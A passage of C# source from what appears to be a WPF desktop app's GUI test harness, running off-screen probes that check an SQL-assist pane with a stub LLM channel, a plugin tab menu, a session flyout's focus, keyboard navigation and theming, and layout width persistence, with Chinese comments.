                            }
                            catch (Exception ex) { sb.AppendLine("[WARN] plan png " + baseName + " " + ex.Message); }
                        };
                        savePlanPng("light");
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            themeT.GetMethod("Apply", SF).Invoke(null, new object[] { true, null, null, null });
                            call(pane, "ApplyTheme", new object[] { true });
                            main.UpdateLayout();
                        });
                        var estDarkA10 = ((System.Windows.Media.SolidColorBrush)get(pane, "GuiTestPlanEstIconFill")).Color;
                        var actDarkA10 = ((System.Windows.Media.SolidColorBrush)get(pane, "GuiTestPlanExecIconFill")).Color;
                        check(estDarkA10 == secA9 && actDarkA10 == secA9,
                            "A10 暗色执行计划图标随主题", "est=" + estDarkA10 + " act=" + actDarkA10);
                        var lineHiDarkA11 = ((System.Windows.Media.SolidColorBrush)themeT.GetProperty("LineHighlight").GetValue(null)).Color;
                        var cardDarkA11 = ((System.Windows.Media.SolidColorBrush)themeT.GetProperty("CardBg").GetValue(null)).Color;
                        check(lineHiDarkA11.R > cardDarkA11.R && lineHiDarkA11.R - cardDarkA11.R <= 5,
                            "A11 暗色当前行高亮比卡片亮 2–5 阶（旧 8 阶太灰）",
                            "lineHi=" + lineHiDarkA11 + " card=" + cardDarkA11);
                        savePlanPng("dark");
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            themeT.GetMethod("Apply", SF).Invoke(null, new object[] { false, null, null, null });
                            call(pane, "ApplyTheme", new object[] { false });
                            main.UpdateLayout();
                        });

                        // 收尾：卸假通道 + 关 SQL 页签
                        scall(wbT, null, "SetLlmChannel", new object[] { null });
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestCloseSideTabByTitle("SQL"));
                        await Task.Delay(300);
                    }
                    catch (Exception ex)
                    {
                        sb.AppendLine("[FAIL] exception " + ex);
                        fail.Add("exception");
                    }
                    try { SqlAssistProbeResetChannel(); } catch { }
                    string report = (fail.Count == 0 ? "RESULT=PASS" : "RESULT=FAIL")
                        + (fail.Count > 0 ? " failed=[" + string.Join(",", fail) + "]" : "")
                        + Environment.NewLine + sb;
                    File.WriteAllText(outFile, report, new System.Text.UTF8Encoding(true));
                    AppLogger.Info("[sqlassistprobe] " + report.Replace(Environment.NewLine, " | "));
                    exit = fail.Count == 0 ? 0 : 1;
                    await Task.Delay(200);
                    app.Dispatcher.InvokeShutdown();
                };
                main.WindowStartupLocation = System.Windows.WindowStartupLocation.Manual;
                main.Left = -20000;
                main.Top = 0;
                main.ShowInTaskbar = false;
                app.Run(main);
            }
            finally
            {
                try { ConversationStore.Shutdown(); } catch { }
                try { SqlAssistProbeResetChannel(); } catch { }
                restoreFile(tabsPath, tabsBackup);
                restoreFile(histPath, histBackup);
                restoreFile(setPath, setBackup);
                AppLogger.Info("[sqlassistprobe] exit " + exit);
                Environment.Exit(exit);
            }
        }

        /// <summary>--sqlassistprobe 收尾：把插件静态通道清空（探针在进程内多次开关，防泄漏到宿主其他面）。</summary>
        private static void SqlAssistProbeResetChannel()
        {
            try
            {
                var asm = AppDomain.CurrentDomain.GetAssemblies()
                    .FirstOrDefault(a => a.GetName().Name == "WinAgent.Sql.Plugin");
                var wb = asm != null ? asm.GetType("WinAgent.Sql.Plugin.SqlWorkbench") : null;
                if (wb != null)
                    wb.GetMethod("SetLlmChannel", System.Reflection.BindingFlags.Static | System.Reflection.BindingFlags.Public)
                        .Invoke(null, new object[] { null });
            }
            catch { }
        }

        /// <summary>--sqlassistprobe 的 LLM 通道桩（契约 v1.4；不触网络、同步返回固定文案）。</summary>
        private sealed class SqlAssistProbeFakeChannel : WinAgent.Plugins.Abstractions.ILlmCompletionHost
        {
            public int Calls;
            public string Reply = "SELECT 1";
            public bool Available = true;
            public WinAgent.Plugins.Abstractions.LlmCompletionRequest LastRequest;
            public bool IsCompletionAvailable { get { return Available; } }
            public Task<WinAgent.Plugins.Abstractions.LlmCompletionResult> CompleteAsync(
                WinAgent.Plugins.Abstractions.LlmCompletionRequest request, CancellationToken ct)
            {
                Calls++;
                LastRequest = request;
                return Task.FromResult(Reply == null ? null : new WinAgent.Plugins.Abstractions.LlmCompletionResult { Text = Reply });
            }
            public List<WinAgent.Plugins.Abstractions.LlmModelInfo> ListModels()
            {
                return new List<WinAgent.Plugins.Abstractions.LlmModelInfo>();
            }
        }

        /// <summary>--addtabprobe：标题行「＋」真鼠标点击探针（2026-11-06 用户实录「点击+号按钮
        /// 没有弹出插件菜单」）。真窗口置于屏内 → 等 SQL 插件登记 → 真 LEFTDOWN/UP 点＋ →
        /// 断言页签选择菜单弹出且含 SQL。合成 RaiseEvent 绕过 caption 拖拽，测不出 DragMove
        /// 吞掉 MouseLeftButtonUp 的现场。</summary>
        private static void RunAddTabProbe(string outFile)
        {
            InitCommon();
            if (Config.Agent.Plugins == null) Config.Agent.Plugins = new System.Collections.Generic.Dictionary<string, Core.Plugins.PluginStateRecord>();
            Config.Agent.Plugins["sql"] = new Core.Plugins.PluginStateRecord { State = Core.Plugins.PluginStates.Enabled };
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                try { File.WriteAllText(outFile, "ui exception: " + e.Exception); } catch { }
            };
            MainWindow main = null;
            try { main = new MainWindow(Config); }
            catch (Exception ex)
            {
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                Environment.Exit(2);
                return;
            }
            int exit = 2;
            main.Loaded += async (s, e) =>
            {
                var sb = new System.Text.StringBuilder();
                var fail = new List<string>();
                Action<bool, string, string> check = (cond, name, detail) =>
                {
                    sb.AppendLine((cond ? "[PASS] " : "[FAIL] ") + name + " " + detail);
                    if (!cond) fail.Add(name);
                };
                try
                {
                    bool registered = false;
                    for (int i = 0; i < 40; i++)
                    {
                        await main.Dispatcher.InvokeAsync(() => { registered = WinAgent.UI.SidePaneRegistry.Find("plugin:sql") != null; });
                        if (registered) break;
                        await Task.Delay(500);
                    }
                    check(registered, "SQL 插件已登记进侧栏注册表", "registered=" + registered);
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.GuiTestApplyLayoutMode(false, true, true);
                        main.UpdateLayout();
                    });
                    await Task.Delay(400);
                    string menuTitles = "";
                    await main.Dispatcher.InvokeAsync(() => menuTitles = main.GuiTestSideTabMenuTitles() ?? "");
                    check(menuTitles.IndexOf("SQL", StringComparison.Ordinal) >= 0,
                        "点击前页签菜单已含 SQL 条目", "titles=[" + menuTitles + "]");
                    // 真点击必须命中本窗：置顶 + 激活，避免点到桌面上别的窗口
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.Topmost = true;
                        try { main.Activate(); } catch { }
                        main.UpdateLayout();
                    });
                    await Task.Delay(300);
                    var done = new System.Threading.Tasks.TaskCompletionSource<string>();
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestAddTabRealClickProbe(r => done.SetResult(r)));
                    string report = await done.Task;
                    check(report.IndexOf("RESULT=PASS", StringComparison.Ordinal) >= 0,
                        "真鼠标点＋弹出插件菜单", report);
                    await main.Dispatcher.InvokeAsync(() => main.Topmost = false);
                }
                catch (Exception ex)
                {
                    sb.AppendLine("[FAIL] exception " + ex);
                    fail.Add("exception");
                }
                string reportAll = (fail.Count == 0 ? "RESULT=PASS" : "RESULT=FAIL")
                    + (fail.Count > 0 ? " failed=[" + string.Join(",", fail) + "]" : "")
                    + Environment.NewLine + sb;
                File.WriteAllText(outFile, reportAll, new System.Text.UTF8Encoding(true));
                AppLogger.Info("[addtabprobe] " + reportAll.Replace(Environment.NewLine, " | "));
                exit = fail.Count == 0 ? 0 : 1;
                await Task.Delay(200);
                app.Dispatcher.InvokeShutdown();
            };
            main.WindowStartupLocation = System.Windows.WindowStartupLocation.Manual;
            main.Left = 120;
            main.Top = 120;
            main.ShowInTaskbar = false;
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info("[addtabprobe] exit " + exit);
            Environment.Exit(exit);
        }

        /// <summary>--flyoutprobe：中+右栏 composer「左栏」入口 + 工作区/会话浮层端到端探针。
        /// 离屏真窗（Left=-20000，隔离真实鼠标），走布局真实口与浮层真实开合/键盘路径。</summary>
        private static void RunFlyoutProbe(string outFile, string pngDir)
        {
            InitCommon();
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                try { File.WriteAllText(outFile, "ui exception: " + e.Exception); } catch { }
            };
            MainWindow main = null;
            try { main = new MainWindow(Config); }
            catch (Exception ex)
            {
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                Environment.Exit(2);
                return;
            }
            int exit = 2;
            main.Loaded += async (s, e) =>
            {
                var sb = new System.Text.StringBuilder();
                var fail = new List<string>();
                Action<bool, string, string> check = (cond, name, detail) =>
                {
                    sb.AppendLine((cond ? "[PASS] " : "[FAIL] ") + name + " " + detail);
                    if (!cond) fail.Add(name);
                };
                // 离屏窗口偶尔不自激活（WPF 非活动窗口不接收键盘焦点）——先激活再断言，模拟真实点击打开
                async Task EnsureActive()
                {
                    if (main.IsActive) return;
                    for (int i = 0; i < 30 && !main.IsActive; i++)
                    {
                        await main.Dispatcher.InvokeAsync(() => { try { main.Activate(); } catch { } });
                        await Task.Delay(60);
                    }
                }
                async Task<bool> WaitFlyoutFocused(int ms)
                {
                    for (int waited = 0; waited < ms; waited += 50)
                    {
                        bool f = false;
                        await main.Dispatcher.InvokeAsync(() => f = main.GuiTestFlyoutSearchFocused());
                        if (f) return true;
                        await Task.Delay(50);
                    }
                    return false;
                }
                // 打开时会拉一轮后台快照，回投会重渲染行（重置键盘高亮）——等这轮落定再按键
                async Task WaitRefreshSettled(int before, int ms)
                {
                    for (int waited = 0; waited < ms; waited += 50)
                    {
                        int now = before;
                        await main.Dispatcher.InvokeAsync(() => now = main.GuiTestFlyoutRefreshCount);
                        if (now != before) { await Task.Delay(120); return; }
                        await Task.Delay(50);
                    }
                }
                try
                {
                    await Task.Delay(1200);
                    // ① 中+右栏：左栏收起 → composer 左栏键出现；三栏全开时不出现
                    await main.Dispatcher.InvokeAsync(() => { main.GuiTestApplyLayoutMode(true, true, true); main.UpdateLayout(); });
                    await Task.Delay(320);
                    bool btnAll = true;
                    await main.Dispatcher.InvokeAsync(() => btnAll = main.GuiTestComposerSidebarButtonVisible());
                    check(!btnAll, "111（左栏开）composer 左栏键隐藏", "visible=" + btnAll);
                    if (pngDir != null)
                    {
                        try
                        {
                            Directory.CreateDirectory(pngDir);
                            main.GuiTestSaveComposerToolbarPng(Path.Combine(pngDir, "toolbar-111.png"));
                            main.GuiTestSaveComposerPanelPng(Path.Combine(pngDir, "composer-111.png"));
                        }
                        catch { }
                    }

                    await main.Dispatcher.InvokeAsync(() => { main.GuiTestApplyLayoutMode(false, true, true); main.UpdateLayout(); });
                    await Task.Delay(320);
                    bool btn011 = false;
                    await main.Dispatcher.InvokeAsync(() => btn011 = main.GuiTestComposerSidebarButtonVisible());
                    check(btn011, "011（中+右）composer 左栏键可见", "visible=" + btn011);
                    // 正文行左右留白对称（2026-11-05 用户裁定：折叠三角隐藏后回收其 33px
                    // 右侧槽位）——左内边距应≈右内边距≈ContentPadH，而非旧的 12 vs 45。
                    string insets = "-";
                    await main.Dispatcher.InvokeAsync(() => insets = main.GuiTestComposerInsets());
                    int InsetsOf(string s, string k)
                    {
                        var seg = (s ?? "").Split(' ').FirstOrDefault(x => x.StartsWith(k));
                        int v;
                        return seg != null && int.TryParse(seg.Substring(k.Length), out v) ? v : -9999;
                    }
                    int insL = InsetsOf(insets, "left="), insR = InsetsOf(insets, "right=");
                    check(insL > 0 && Math.Abs(insL - insR) <= 1,
                        "输入正文左右留白对称（折叠钮槽位已回收）", insets);
                    if (pngDir != null)
                    {
                        try
                        {
                            Directory.CreateDirectory(pngDir);
                            main.GuiTestSaveComposerToolbarPng(Path.Combine(pngDir, "toolbar-011.png"));
                            main.GuiTestSaveComposerPanelPng(Path.Combine(pngDir, "composer-011.png"));
                        }
                        catch { }
                    }

                    // ② 打开浮层：几何 / 搜索框焦点（R1：WPF Popup 能否拿键盘焦点）
                    await EnsureActive();
                    int refresh0 = 0;
                    await main.Dispatcher.InvokeAsync(() => refresh0 = main.GuiTestFlyoutRefreshCount);
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestOpenSidebarFlyout());
                    await Task.Delay(150);
                    await WaitRefreshSettled(refresh0, 3000);
                    bool focused = await WaitFlyoutFocused(1500);
                    bool open = false;
                    string geo = "";
                    int rows = 0;
                    string first = "";
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        open = main.GuiTestSidebarFlyoutOpen;
                        geo = main.GuiTestFlyoutGeometry();
                        rows = main.GuiTestFlyoutSessionCount;
                        first = main.GuiTestFlyoutFirstSessionTitle;
                    });
                    check(open, "浮层已打开", "open=" + open);
                    check(focused, "Popup 内搜索框获得键盘焦点", "focus=" + focused);
                    check(rows > 0, "浮层有会话行（取本机会话库）", "rows=" + rows + " first=" + first);
                    string geoD;
                    bool geoOk = ParseFlyoutGeometry(geo, out geoD);
                    check(geoOk, "浮层几何（344 宽 / 界内 / 悬于按钮上方）", geoD);

                    // ③ ↑↓ 键盘导航（Down→0、Down→1、Up→0）
                    int k1 = -1, k2 = -1, k3 = -1;
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestFlyoutKey(System.Windows.Input.Key.Down));
                    await Task.Delay(90);
                    await main.Dispatcher.InvokeAsync(() => k1 = main.GuiTestFlyoutKbIndex);
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestFlyoutKey(System.Windows.Input.Key.Down));
                    await Task.Delay(90);
                    await main.Dispatcher.InvokeAsync(() => k2 = main.GuiTestFlyoutKbIndex);
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestFlyoutKey(System.Windows.Input.Key.Up));
                    await Task.Delay(90);
                    await main.Dispatcher.InvokeAsync(() => k3 = main.GuiTestFlyoutKbIndex);
                    check(k1 == 0 && k2 == 1 && k3 == 0, "↑↓ 逐行移动高亮", "i=" + k1 + "," + k2 + "," + k3);
                    if (pngDir != null)
                    {
                        try { SavePng(RenderElement(main.GuiTestFlyoutShellVisual), Path.Combine(pngDir, "flyout-kb.png")); }
                        catch { }
                    }

                    // ④ Esc 关闭
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestFlyoutKey(System.Windows.Input.Key.Escape));
                    await Task.Delay(250);
                    bool closedEsc = false;
                    await main.Dispatcher.InvokeAsync(() => closedEsc = !main.GuiTestSidebarFlyoutOpen);
                    check(closedEsc, "Esc 关闭浮层", "closed=" + closedEsc);

                    // ⑤ 搜索过滤 + 清空恢复
                    await EnsureActive();
                    int refresh5 = 0;
                    await main.Dispatcher.InvokeAsync(() => refresh5 = main.GuiTestFlyoutRefreshCount);
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestOpenSidebarFlyout());
                    await Task.Delay(150);
                    await WaitRefreshSettled(refresh5, 3000);
                    int rowsNone = -1, rowsBack = -1;
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestFlyoutSetSearch("zzz-绝不可能命中的查询"));
                    await Task.Delay(120);
                    await main.Dispatcher.InvokeAsync(() => rowsNone = main.GuiTestFlyoutSessionCount);
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestFlyoutSetSearch(""));
                    await Task.Delay(120);
                    await main.Dispatcher.InvokeAsync(() => rowsBack = main.GuiTestFlyoutSessionCount);
                    check(rowsNone == 0 && rowsBack > 0, "搜索过滤/清空恢复", "none=" + rowsNone + " back=" + rowsBack);
                    if (pngDir != null)
                    {
                        try
                        {
                            await main.Dispatcher.InvokeAsync(() => main.GuiTestFlyoutSetSearch("解读"));
                            await Task.Delay(150);
                            SavePng(RenderElement(main.GuiTestFlyoutShellVisual), Path.Combine(pngDir, "flyout-search.png"));
                            await main.Dispatcher.InvokeAsync(() => main.GuiTestFlyoutSetSearch(""));
                            await Task.Delay(120);
                        }
                        catch { }
                    }

                    // ⑥ Enter 打开首行（关浮层 + 载入会话）
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestFlyoutKey(System.Windows.Input.Key.Down));
                    await Task.Delay(60);
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestFlyoutKey(System.Windows.Input.Key.Enter));
                    await Task.Delay(700);
                    bool closedEnter = false;
                    await main.Dispatcher.InvokeAsync(() => closedEnter = !main.GuiTestSidebarFlyoutOpen);
                    check(closedEnter, "↑↓ 选中后 Enter 打开会话并关浮层", "closed=" + closedEnter);

                    // ⑦ 鼠标点首行打开
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestOpenSidebarFlyout());
                    await Task.Delay(400);
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestFlyoutClickFirstSession());
                    await Task.Delay(500);
                    bool closedClick = false;
                    await main.Dispatcher.InvokeAsync(() => closedClick = !main.GuiTestSidebarFlyoutOpen);
                    check(closedClick, "点会话行打开并关浮层", "closed=" + closedClick);

                    // ⑧ 栏位组合：左栏展开 → 入口消失；仅中栏 → 入口在；仅右栏 → 入口不在
                    await main.Dispatcher.InvokeAsync(() => { main.GuiTestApplyLayoutMode(true, true, true); main.UpdateLayout(); });
                    await Task.Delay(320);
                    bool btnBack = true;
                    await main.Dispatcher.InvokeAsync(() => btnBack = main.GuiTestComposerSidebarButtonVisible());
                    check(!btnBack, "回三栏后入口消失", "visible=" + btnBack);

                    await main.Dispatcher.InvokeAsync(() => { main.GuiTestApplyLayoutMode(false, true, false); main.UpdateLayout(); });
                    await Task.Delay(320);
                    bool btn010 = false;
                    await main.Dispatcher.InvokeAsync(() => btn010 = main.GuiTestComposerSidebarButtonVisible());
                    check(btn010, "010（仅中栏）入口可见", "visible=" + btn010);

                    await main.Dispatcher.InvokeAsync(() => { main.GuiTestApplyLayoutMode(false, false, true); main.UpdateLayout(); });
                    await Task.Delay(320);
                    bool btn001 = true;
                    await main.Dispatcher.InvokeAsync(() => btn001 = main.GuiTestComposerSidebarButtonVisible());
                    check(!btn001, "001（仅右栏，无输入面板）入口不可见", "visible=" + btn001);

                    // ⑨ PNG 目检（011 打开态：浮层壳整棵渲染）
                    await main.Dispatcher.InvokeAsync(() => { main.GuiTestApplyLayoutMode(false, true, true); main.UpdateLayout(); });
                    await Task.Delay(320);
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestOpenSidebarFlyout());
                    await Task.Delay(500);
                    int ink = 0, inkDiff = 0;
                    System.Windows.Media.Color fill = System.Windows.Media.Colors.Transparent;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        try
                        {
                            var rtb = RenderElement(main.GuiTestFlyoutShellVisual);
                            ink = CountOpaquePixels(rtb);
                            inkDiff = CountDiffPixels(rtb, 10, 10, 40);
                            fill = SamplePixel(rtb, 4, 100);   // 左内边距槽：纯壳底色（内容区从 8px 起）
                        }
                        catch { }
                    });
                    if (pngDir != null)
                    {
                        try
                        {
                            Directory.CreateDirectory(pngDir);
                            var shell = main.GuiTestFlyoutShellVisual;
                            SavePng(RenderElement(shell), Path.Combine(pngDir, "flyout-open.png"));
                        }
                        catch { }
                    }
                    check(inkDiff > 5000, "浮层壳渲染有内容（非底色像素）", "opaque=" + ink + " diff=" + inkDiff);
                    check(fill.R == 255 && fill.G == 255 && fill.B == 255 && fill.A == 255,
                        "浅色浮层底色为白（ElevatedFill）",
                        "fill=#" + fill.R.ToString("X2") + fill.G.ToString("X2") + fill.B.ToString("X2") + " a=" + fill.A);
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestCloseSidebarFlyout());

                    // ⑩ 暗色主题：ApplyTheme 丢弃旧壳 → 重开后仍是可渲染的浮层（明暗两套调色板）
                    string origBg = Config.Agent?.PanelBg;
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestSetPanelBgForTheme("#1E1E1E"));
                    await Task.Delay(400);
                    await EnsureActive();
                    int refresh10 = 0;
                    await main.Dispatcher.InvokeAsync(() => refresh10 = main.GuiTestFlyoutRefreshCount);
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestOpenSidebarFlyout());
                    await Task.Delay(150);
                    await WaitRefreshSettled(refresh10, 3000);
                    await WaitFlyoutFocused(1500);
                    bool darkOpen = false, darkFocus = false;
                    int darkInk = 0, darkDiff = 0;
                    System.Windows.Media.Color darkFill = System.Windows.Media.Colors.Transparent;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        darkOpen = main.GuiTestSidebarFlyoutOpen;
                        darkFocus = main.GuiTestFlyoutSearchFocused();
                        try
                        {
                            var rtb = RenderElement(main.GuiTestFlyoutShellVisual);
                            darkInk = CountOpaquePixels(rtb);
                            darkDiff = CountDiffPixels(rtb, 10, 10, 40);
                            darkFill = SamplePixel(rtb, 4, 100);
                        }
                        catch { }
                    });
                    check(darkOpen, "暗色主题下浮层可打开", "open=" + darkOpen);
                    check(darkDiff > 5000, "暗色主题浮层渲染有内容（非底色像素）",
                        "opaque=" + darkInk + " diff=" + darkDiff + " focus=" + darkFocus);
                    check(darkFill.R == 67 && darkFill.G == 69 && darkFill.B == 74 && darkFill.A == 255,
                        "暗色浮层底色为 ElevatedFill #43454A",
                        "fill=#" + darkFill.R.ToString("X2") + darkFill.G.ToString("X2") + darkFill.B.ToString("X2") + " a=" + darkFill.A);
                    if (pngDir != null)
                    {
                        try { SavePng(RenderElement(main.GuiTestFlyoutShellVisual), Path.Combine(pngDir, "flyout-dark.png")); }
                        catch { }
                    }
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestSetPanelBgForTheme(origBg));
                    await Task.Delay(300);

                    // ⑪ 标题行右端=设置（2026-11-06 用户需求：原「展开左栏」钮改设置，
                    //    点击打开主程序设置对话框并关浮层）
                    await main.Dispatcher.InvokeAsync(() => { main.GuiTestApplyLayoutMode(false, true, true); main.UpdateLayout(); });
                    await Task.Delay(320);
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestOpenSidebarFlyout());
                    await Task.Delay(400);
                    string headerTip = "";
                    await main.Dispatcher.InvokeAsync(() => headerTip = main.GuiTestFlyoutHeaderTip());
                    check(headerTip == "设置", "标题行右端动作=设置", "tip=" + headerTip);
                    if (pngDir != null)
                    {
                        try { SavePng(RenderElement(main.GuiTestFlyoutShellVisual), Path.Combine(pngDir, "flyout-settings-btn.png")); }
                        catch { }
                    }
                    bool settingsClicked = false;
                    await main.Dispatcher.InvokeAsync(() => settingsClicked = main.GuiTestFlyoutClickSettings());
                    await Task.Delay(500);
                    bool settingsOpen = false, flyoutClosedBySettings = false;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        settingsOpen = main.GuiTestSettingsWindowOpen;
                        flyoutClosedBySettings = !main.GuiTestSidebarFlyoutOpen;
                    });
                    check(settingsClicked && settingsOpen, "点设置=打开主程序设置对话框",
                        "clicked=" + settingsClicked + " open=" + settingsOpen);
                    check(flyoutClosedBySettings, "点设置后浮层关闭", "closed=" + flyoutClosedBySettings);
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestCloseSettings());
                    await Task.Delay(250);
                }
                catch (Exception ex)
                {
                    sb.AppendLine("[FAIL] exception " + ex);
                    fail.Add("exception");
                }
                string report = (fail.Count == 0 ? "RESULT=PASS" : "RESULT=FAIL")
                    + (fail.Count > 0 ? " failed=[" + string.Join(",", fail) + "]" : "")
                    + Environment.NewLine + sb;
                File.WriteAllText(outFile, report, new System.Text.UTF8Encoding(true));
                AppLogger.Info("[flyoutprobe] " + report.Replace(Environment.NewLine, " | "));
                exit = fail.Count == 0 ? 0 : 1;
                await Task.Delay(200);
                app.Dispatcher.InvokeShutdown();
            };
            main.WindowStartupLocation = System.Windows.WindowStartupLocation.Manual;
            main.Left = -20000;
            main.Top = 0;
            main.ShowInTaskbar = false;
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info("[flyoutprobe] exit " + exit);
            Environment.Exit(exit);
        }

        /// <summary>--flyoutprobe 几何解析：x/y/w/h/btnX/btnY/winW 原子断言（值来自
        /// MainWindow.GuiTestFlyoutGeometry，DIP 坐标）。</summary>
        private static bool ParseFlyoutGeometry(string raw, out string detail)
        {
            double x = -1, y = -1, w = -1, h = -1, bx = -1, by = -1, winW = -1, winH = -1;
            foreach (var part in (raw ?? "").Split(','))
            {
                var kv = part.Split('=');
                if (kv.Length != 2) continue;
                double v;
                if (!double.TryParse(kv[1], out v)) continue;
                switch (kv[0].Trim())
                {
                    case "x": x = v; break;
                    case "y": y = v; break;
                    case "w": w = v; break;
                    case "h": h = v; break;
                    case "btnX": bx = v; break;
                    case "btnY": by = v; break;
                    case "winW": winW = v; break;
                    case "winH": winH = v; break;
                }
            }
            bool ok = w >= 343 && w <= 345
                      && x >= 7.5 && winW > 0 && x + w <= winW - 7.5
                      && y >= 7.5
                      && by > 0 && y + h <= by - 4        // 悬于按钮上方（设计 8px 空隙）
                      && winH > 0 && y + h <= winH - 7.5;  // 整窗界内
            detail = raw + " ok=" + ok
                + " [w=" + w + " xIn=" + (x >= 7.5 && winW > 0 && x + w <= winW - 7.5)
                + " above=" + (by > 0 && y + h <= by - 4)
                + " yIn=" + (winH > 0 && y + h <= winH - 7.5) + "]";
            return ok;
        }

        /// <summary>--layoutpersistprobe：分栏模式与各模式栏宽比例持久化探针（2026-11-04 用户需求
        /// 「选了分栏模式并调整栏宽，下次打开也按这个比例」）——离屏真窗 + 临时 config：
        /// ①三栏下调侧栏 320/文档 400（受聊天列 420 下限钳制，三栏下文档上限≈429），
        /// 中+右下文档 460，来回切换各回各的；
        /// ①b 改窗宽（走真最大化同一条 SizeChanged 链）：侧栏/文档栏按比例放大，缩回原宽
        /// 恢复原像素——最大化不压扁比例；
        /// ②GuiTestSaveLayoutState（关窗同一条链）写临时 config，重新 Load 断言模式与比例落盘；
        /// ③切走再走启动同一条恢复链，断言模式与栏宽比例还原。</summary>
        private static void RunLayoutPersistProbe(string outFile)
        {
            InitCommon();
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            int exit = 2;
            string cfgPath = Path.Combine(Path.GetTempPath(), "winagent-layoutpersist-" + Guid.NewGuid().ToString("N") + ".json");
            MainWindow main = null;
            try
            {
                try { File.Delete(cfgPath); } catch { }
                main = new MainWindow(HarnessConfig.Load(cfgPath), persistLayout: true);
            }
            catch (Exception ex)
            {
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                Environment.Exit(2);
                return;
            }
            main.WindowStartupLocation = System.Windows.WindowStartupLocation.Manual;
            main.Left = -20000;
            main.Top = 0;
            main.ShowInTaskbar = false;
            main.Loaded += async (s, e) =>
            {
                var log = new System.Text.StringBuilder();
                bool pass = true;
                Action<bool, string> check = (ok, what) =>
                {
                    if (!ok) pass = false;
                    log.Append((ok ? "ok " : "BAD ") + what + "; ");
                };
                try
                {
                    await Task.Delay(400);   // 首轮布局/主题就绪

                    // ① 三栏：侧栏 320 / 文档 400（各自定稿）
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.GuiTestApplyLayoutMode(true, true, true);
                        main.UpdateLayout();
                        main.GuiTestSetSidebarWidth(320);
                        main.GuiTestSetDocPaneWidth(400);
                        main.UpdateLayout();
                    });
                    await Task.Delay(180);

                    // ①b 最大化/还原保持比例（2026-11-04 用户需求「点击最大化按钮后，应该保存
                    // 比例」）：改窗宽走与真最大化同一条 SizeChanged 链——侧栏/文档栏按比例
                    // 放大，缩回原宽恢复原像素；关窗落盘的比例不被最大化的窗宽压扁。
                    int win1 = 0, root1 = 0, side1 = 0, doc1 = 0;
                    string g1 = null, geom1 = null;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.UpdateLayout();
                        win1 = (int)Math.Round(main.ActualWidth);
                        geom1 = main.GuiTestWindowWidthRead() + " " + main.GuiTestLayoutRatiosRead();
                        g1 = main.GuiTestLayoutRead();
                    });
                    root1 = RootWidthOf(geom1);
                    side1 = LayoutColOf(g1, "L");
                    doc1 = LayoutColOf(g1, "R");
                    int slot1 = root1 - side1 - 5;
                    int win2 = win1 + 420;
                    string g2 = null, geom2 = null;
                    await main.Dispatcher.InvokeAsync(() => main.Width = win2);
                    await Task.Delay(250);
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.UpdateLayout();
                        geom2 = main.GuiTestWindowWidthRead() + " " + main.GuiTestLayoutRatiosRead();
                        g2 = main.GuiTestLayoutRead();
                    });
                    int root2 = RootWidthOf(geom2);
                    int side2 = LayoutColOf(g2, "L"), doc2 = LayoutColOf(g2, "R");
                    int slot2 = root2 - side2 - 5;
                    int expSide2 = (int)Math.Round(side1 * (double)root2 / root1);
                    int expDoc2 = (int)Math.Round(doc1 * (double)slot2 / slot1);
                    check(Math.Abs(side2 - expSide2) <= 3 && Math.Abs(doc2 - expDoc2) <= 4,
                        "max-sim[L=" + side2 + "~" + expSide2 + " R=" + doc2 + "~" + expDoc2 + "] " + geom2);
                    // ①c 最大化态关窗落盘：比例须与最大化前一致（不被放大后的窗宽压扁）
                    HarnessConfig maxCfg = null;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.GuiTestSaveLayoutState();
                        maxCfg = HarnessConfig.Load(cfgPath);
                    });
                    HarnessConfig.LayoutWidthMemory maxMem111 = null;
                    maxCfg?.LayoutWidths?.TryGetValue("111", out maxMem111);
                    double expSideRatio = (double)side1 / root1;
                    double expDocRatio = (double)doc1 / slot1;
                    check(maxCfg != null && maxCfg.LayoutMode == "111"
                          && maxMem111?.SidebarRatio is double msr && Math.Abs(msr - expSideRatio) <= 0.003
                          && maxMem111?.DocRatio is double mdr && Math.Abs(mdr - expDocRatio) <= 0.004,
                        "max-save[mode=" + (maxCfg?.LayoutMode ?? "-")
